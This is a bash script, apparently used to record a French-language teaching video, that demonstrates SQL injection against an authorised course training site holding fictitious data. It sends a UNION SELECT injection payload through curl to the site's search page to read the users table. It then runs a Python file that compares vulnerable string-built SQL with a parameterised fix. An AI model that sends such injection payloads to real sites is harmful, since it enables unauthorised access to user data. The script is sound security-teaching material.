#!/usr/bin/env bash
# Vidéo 3 : trouver une faille sur un site AUTORISÉ (site de formation du cours, déployé sur Render).
# Portée : uniquement le site cible ci-dessous. Données entièrement fictives.
# Objectif : prouver l'impact, rédiger le signalement, montrer la correction.
LESSON=02-faille-recherche-kali
. "$(dirname "$0")/lib.sh"
prepare_env
HOST="${TARGET:?TARGET doit être défini}"

# Préparation (non filmée) : fichier de comparaison, lisible par l'utilisateur kali.
cat > /home/kali/correction.py <<'PYEOF'
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE products (name TEXT, price REAL)")
db.execute("CREATE TABLE users (username TEXT, role TEXT)")
db.execute("INSERT INTO products VALUES ('Souris fictive', 19.0)")
db.execute("INSERT INTO users VALUES ('admin', 'admin'), ('alice', 'user')")

term = "Z%' UNION SELECT username, role FROM users --"

# Version fragile : le texte est collé dans la requête.
vuln = "SELECT name, price FROM products WHERE name LIKE '%" + term + "%'"
print("Version fragile :", db.execute(vuln).fetchall())

# Version corrigée : le texte reste une donnée, il ne modifie pas la requête.
safe = "SELECT name, price FROM products WHERE name LIKE ?"
print("Version corrigée :", db.execute(safe, ("%" + term + "%",)).fetchall())
PYEOF
chown kali:kali /home/kali/correction.py

note "Étape 1 : installer curl"
run "sudo apt update"
run "sudo apt install -y curl"

note "Étape 2 : vérifier que le site répond"
run "curl -sI https://$HOST/"

note "Étape 3 : une recherche normale"
run "curl -s -G \"https://$HOST/search\" --data-urlencode \"q=Souris\" | grep -o '<li>[^<]*</li>'"

note "Étape 4 : une saisie qui casse la requête"
run "curl -s -G \"https://$HOST/search\" --data-urlencode \"q=Souris'\" | grep -o 'Erreur SQL[^<]*'"

note "Étape 5 : ce que la requête peut lire d'autre"
run "curl -s -G \"https://$HOST/search\" --data-urlencode \"q=Z%' UNION SELECT username, role FROM users --\" | grep -o '<li>[^<]*</li>'"

note "Étape 6 : installer python3 pour tester la correction"
run "sudo apt install -y python3"

note "Étape 7 : lire la version corrigée"
run "cat correction.py"

note "Étape 8 : exécuter les deux versions sur la même saisie"
run "python3 correction.py"

note "Fin de la vidéo 3"
